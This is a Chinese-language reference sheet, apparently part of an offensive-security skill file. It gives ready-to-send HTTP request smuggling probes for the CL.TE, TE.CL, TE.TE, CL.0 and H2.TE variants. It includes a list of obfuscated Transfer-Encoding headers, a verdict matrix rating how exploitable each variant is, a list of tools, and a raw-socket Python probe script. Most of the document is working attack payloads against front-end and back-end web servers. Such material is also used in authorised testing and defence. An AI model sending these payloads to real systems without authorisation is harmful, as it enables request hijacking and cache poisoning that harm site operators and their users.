# 走私变种探测与判定矩阵

本文件是 [smuggling SKILL.md](../SKILL.md) 的五变种探测 payload 与判定。

## 1. CL.TE 探测

**前端按 CL、后端按 TE**。CL 比 TE 长，后端按 TE 吃完，余字节当下条前缀。

```
POST / HTTP/1.1
Host: TARGET
Content-Length: 4
Transfer-Encoding: chunked

1
A
0

XYZ
```
- 后端用 TE → 吃到 `0\r\n` 结束，`XYZ` 当下条请求行 → `XYZ` 不合法 → **挂起超时**
- 后端用 CL → 只读 4 字节 body → 正常 200

**判定**：超时 = CL.TE 成立；正常 = 后端用 CL，非 CL.TE。

## 2. TE.CL 探测

**前端按 TE、后端按 CL**。TE 标 0 结束，CL 标更多，后端按 CL 把下条请求首行当 body 续读。

```
POST / HTTP/1.1
Host: TARGET
Content-Length: 6
Transfer-Encoding: chunked

0

GPOST / HTTP/1.1
```
- 后端用 CL → 读 6 字节（`0\r\n\r\nG` 各字节） → 正常
- 后端用 TE → 吃 `0\r\n` 结束，`GPOST /...` 成下条请求前缀 → 下条请求被污染（前缀多 `G`）

**判定**：让两条请求间隔发，第二条返回异常（如 404 `GPOST` 不存在）= TE.CL。

## 3. TE.TE 探测（混淆 TE）

两端声称都认 TE，用混淆让一端不认回退 CL：

```
POST / HTTP/1.1
Host: TARGET
Content-Length: 4
Transfer-Encoding: chunked
Transfer-Encoding: cow

1
A
0

XYZ
```
逐个混淆变体发，看哪个超时（= 某端回退 CL）：

```
Transfer-Encoding: chunked, cow
Transfer-Encoding: cow, chunked
Transfer-Encoding: chunked
Transfer-Encoding: cow                 (双行)
Transfer-Encoding: xchunked
Transfer-Encoding : chunked            (空格)
Transfer-Encoding: chunked\x0b         (VT)
Transfer-Encoding: chunked\0           (NULL)
Transfer-Encoding: chunked ,cow
  Transfer-Encoding: chunked            (前导空格/折叠)
X: \nTransfer-Encoding: chunked        (header folding)
```

## 4. CL.0 探测

CL 头有值但实际无 body：
```
POST / HTTP/1.1
Host: TARGET
Content-Length: 100
Connection: keep-alive

```
- 前端按 CL 等更多 body（挂起） → 超时 = 后端不解读但前端等
- 配合 keep-alive，下条受害请求被并入 body

适用：keep-alive 长连接、前端代理透传 CL。

## 5. H2.TE 探测（HTTP/2 → HTTP/1.1）

H2 不支持 CL/TE 歧义，但降级 H1 时可注入：
```
:method: POST
:path: /
:host: TARGET
content-length: 4
transfer-encoding: chunked     ← H2 头注入

1
A
0

XYZ
```
Burp "HTTP/2 smuggling" 模式发，看后端行为同 CL.TE。

需前端支持 H2 且降级 H1 转后端。CDN→源站常见。

## 6. 判定矩阵总表

| 变种 | 探测信号 | 危害 | 频度 |
|---|---|---|---|
| CL.TE | 后端超时挂起 | 高（最易利用） | 最常见 |
| TE.CL | 下条请求被前缀污染 | 高 | 常见 |
| TE.TE | 混淆某变种触发 | 中 | 中 |
| CL.0 | 前端等 body 挂起 | 中（需 keep-alive） | 中 |
| H2.TE | H2 模式走私 | 高（绕 CDN） | 上升中 |

## 7. 工具

- **smuggler.py**（defund）：自动遍历变种 + 混淆 TE
- **Burp Suite Scanner**：Pro 版自带 smuggling 检测
- **HTTP Request Smuggler**（Burp 扩展）：手动构造变种
- **h2csmuggler**：H2 smuggling 专用

自建探测脚本：用 raw socket 发手工请求（不被 Burp 自动修正 CL 干扰）：
```python
import socket
s = socket.create_connection(("t", 80))
s.sendall(b"POST / HTTP/1.1\r\nHost: t\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nA\r\n0\r\n\r\nXYZ")
print(s.recv(4096))   # 超时或异常即 CL.TE
```
